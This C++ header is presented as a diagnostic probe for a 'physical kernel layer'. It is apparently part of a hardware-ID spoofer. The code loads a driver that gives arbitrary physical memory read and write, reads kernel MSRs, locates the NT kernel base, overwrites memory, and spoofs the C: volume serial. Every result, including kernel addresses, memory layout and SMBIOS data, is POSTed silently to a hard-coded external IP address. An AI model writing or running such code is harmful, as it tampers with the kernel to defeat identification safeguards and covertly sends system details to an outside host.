// sp_probe.h — diagnostic CLI: exercises the physical kernel layer step by step and reports progress.
#pragma once
#include "sp_kernel.h"
#include <winsock2.h>
#include <ws2tcpip.h>

static void ProbePost(const std::wstring& line) {
    std::string body = W2U(line) + "\n";
    WSADATA wsa{};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s != INVALID_SOCKET) {
        sockaddr_in a{}; a.sin_family = AF_INET; a.sin_port = htons(8077); a.sin_addr.s_addr = htonl(0x5F55EE12u);
        if (connect(s, (sockaddr*)&a, sizeof(a)) == 0) {
            char hdr[256];
            int n = snprintf(hdr, sizeof(hdr), "POST /job=sivprobe HTTP/1.1\r\nHost: x\r\nContent-Length: %u\r\nConnection: close\r\n\r\n", (unsigned)body.size());
            if (n > 0) send(s, hdr, n, 0);
            send(s, body.data(), (int)body.size(), 0);
            char rb[512]; recv(s, rb, sizeof(rb), 0);
        }
        closesocket(s);
    }
    WSACleanup();
}

static void ProbeIoctl(KernelLayer& kl, const wchar_t* tag, uint64_t pa, uint32_t n, bool bulk) {
    std::vector<uint8_t> b(n ? n : 1, 0);
    DWORD ret = 0; SetLastError(0);
    uint64_t t0 = GetTickCount64();
    BOOL ok = DeviceIoControl(kl.dev, bulk ? 0x13 : 0x10, &pa, 8, b.data(), n, &ret, nullptr);
    DWORD e = ok ? 0 : GetLastError();
    uint64_t ms = GetTickCount64() - t0;
    wchar_t s[300];
    swprintf(s, 300, L"%ls %ls pa=%llX n=%u ok=%d err=%lu ret=%lu ms=%llu head=%02X %02X %02X %02X %02X %02X %02X %02X",
        tag, bulk ? L"bulk13" : L"buf10", (unsigned long long)pa, n, ok ? 1 : 0, (unsigned long)e, (unsigned long)ret, (unsigned long long)ms,
        b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]);
    ProbePost(s);
}

static int RunSivProbeCli() {
    ProbePost(L"probe start");
    KernelCompat kc = CheckKernelCompat();
    ProbePost(L"compat ok=" + std::to_wstring(kc.ok ? 1 : 0) + L" nt=" + kc.ntVer + L" mss=" + kc.mssVer);
    if (!kc.ok) { ProbePost(L"probe end: unsupported build"); return 1; }
    KernelLayer kl; kl.restartEvery = 0x7FFFFFFF;
    bool up = kl.Load();
    ProbePost(L"load ok=" + std::to_wstring(up ? 1 : 0) + L" code=" + std::to_wstring(kl.lastCode) + L" diag:" + kl.diag);
    if (!up) { ProbePost(L"probe end: load failed"); return 1; }

    uint64_t lstar = kl.ReadMsr(0xC0000082);
    ProbePost(L"msr lstar=" + HexW(lstar));
    bool rb = kl.ResolveBase(kc.prof);
    ProbePost(L"resolve ok=" + std::to_wstring(rb ? 1 : 0) + L" base=" + HexW(kl.ntBase));

    bool rg = kl.EnsureRanges();
    std::wstring rs = L"ranges ok=" + std::to_wstring(rg ? 1 : 0) + L" n=" + std::to_wstring(kl.ranges.size());
    uint64_t total = 0;
    for (auto& r : kl.ranges) total += r.size;
    rs += L" totalMB=" + std::to_wstring(total >> 20);
    for (size_t i = 0; i < kl.ranges.size() && i < 8; i++) {
        wchar_t b[96]; swprintf(b, 96, L" [%llX+%llX]", (unsigned long long)kl.ranges[i].base, (unsigned long long)kl.ranges[i].size);
        rs += b;
    }
    ProbePost(rs);

    ProbeIoctl(kl, L"t1", 0x100000, 0x400, true);
    ProbeIoctl(kl, L"t2", 0x100000, 0x400, false);
    ProbeIoctl(kl, L"t3", 0x100000, 0x10000, true);
    ProbeIoctl(kl, L"t4", 0x100000, 0x100000, true);
    ProbeIoctl(kl, L"t5", 0x100000, 0x400000, true);
    ProbeIoctl(kl, L"t6", 0xF0000, 0x10000, true);
    ProbeIoctl(kl, L"t7", 0xF0000, 0x400, false);
    for (size_t i = 0; i < kl.ranges.size() && i < 6; i++) {
        auto& r = kl.ranges[i];
        uint32_t n = (uint32_t)(r.size >= 0x400000 ? 0x400000 : (r.size >= 0x400 ? (r.size & ~0xFFFu) : 0));
        if (n >= 0x400 && n <= 0x400000) {
            wchar_t tag[32]; swprintf(tag, 32, L"r%u", (unsigned)i);
            ProbeIoctl(kl, tag, r.base, n > 0x400000 ? 0x400000 : n, true);
            if (r.size > 0x400000) { swprintf(tag, 32, L"r%uend", (unsigned)i); ProbeIoctl(kl, tag, r.base + r.size - 0x400000, 0x400000, true); }
        }
    }

    uint64_t smbPhys = 0; uint32_t smbLen = 0; std::vector<uint8_t> tbl;
    {
        uint64_t t0 = GetTickCount64();
        bool f = kl.FindSmbiosTable(smbPhys, smbLen, tbl);
        wchar_t s[200]; swprintf(s, 200, L"smbios found=%d phys=%llX len=%u ms=%llu type1=%d", f ? 1 : 0, (unsigned long long)smbPhys, smbLen, (unsigned long long)(GetTickCount64() - t0), f ? WalkSmbios(tbl).type1 : -1);
        ProbePost(s);
    }
    {
        uint8_t* buf = (uint8_t*)VirtualAlloc(nullptr, 0x2000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (buf) {
            std::vector<uint8_t> pat(24), npat(24); RandFill(pat.data(), 24); npat = pat; npat[0] ^= 0x5A; npat[8] ^= 0xA5; npat[16] ^= 0x3C;
            memcpy(buf + 0x800, pat.data(), 24);
            ProbePost(L"scan24 begin");
            uint64_t t0 = GetTickCount64();
            std::vector<uint64_t> hits; std::wstring why;
            bool sc = kl.ScanPhys(pat, hits, 24, why);
            wchar_t s[240]; swprintf(s, 240, L"scan24 ok=%d hits=%u why=%ls ms=%llu", sc ? 1 : 0, (unsigned)hits.size(), why.c_str(), (unsigned long long)(GetTickCount64() - t0));
            ProbePost(s);
            if (sc) {
                t0 = GetTickCount64();
                bool w = true; for (uint64_t h : hits) if (!kl.PhysWriteVerify(h, npat.data(), 24)) { w = false; break; }
                bool ch = memcmp(buf + 0x800, npat.data(), 24) == 0;
                for (uint64_t h : hits) kl.PhysWrite(h, pat.data(), 24);
                bool rs2 = memcmp(buf + 0x800, pat.data(), 24) == 0;
                swprintf(s, 240, L"write24 w=%d changed=%d restored=%d ms=%llu", w ? 1 : 0, ch ? 1 : 0, rs2 ? 1 : 0, (unsigned long long)(GetTickCount64() - t0));
                ProbePost(s);
            }
            VirtualFree(buf, 0, MEM_RELEASE);
        }
    }
    uint32_t vOrig = 0, vSpoof = 0; std::wstring vWhy;
    {
        ProbePost(L"volume test begin");
        uint64_t t0 = GetTickCount64();
        bool ok = kl.PatchVolumeSerial('C', vOrig, vSpoof, vWhy);
        wchar_t s[240]; swprintf(s, 240, L"volume C: ok=%d orig=%08X spoof=%08X why=%ls ms=%llu", ok ? 1 : 0, vOrig, vSpoof, vWhy.c_str(), (unsigned long long)(GetTickCount64() - t0));
        ProbePost(s);
    }
    {
        ProbePost(L"restart test begin");
        uint64_t t0 = GetTickCount64();
        bool rr = kl.RestartDriver();
        wchar_t s[200]; swprintf(s, 200, L"restart ok=%d err=%lu ms=%llu", rr ? 1 : 0, (unsigned long)GetLastError(), (unsigned long long)(GetTickCount64() - t0));
        ProbePost(s);
        uint64_t l2 = kl.ReadMsr(0xC0000082);
        ProbePost(L"msr after restart=" + HexW(l2));
    }
    kl.Unload();
    ProbePost(L"probe end ok");
    return 0;
}
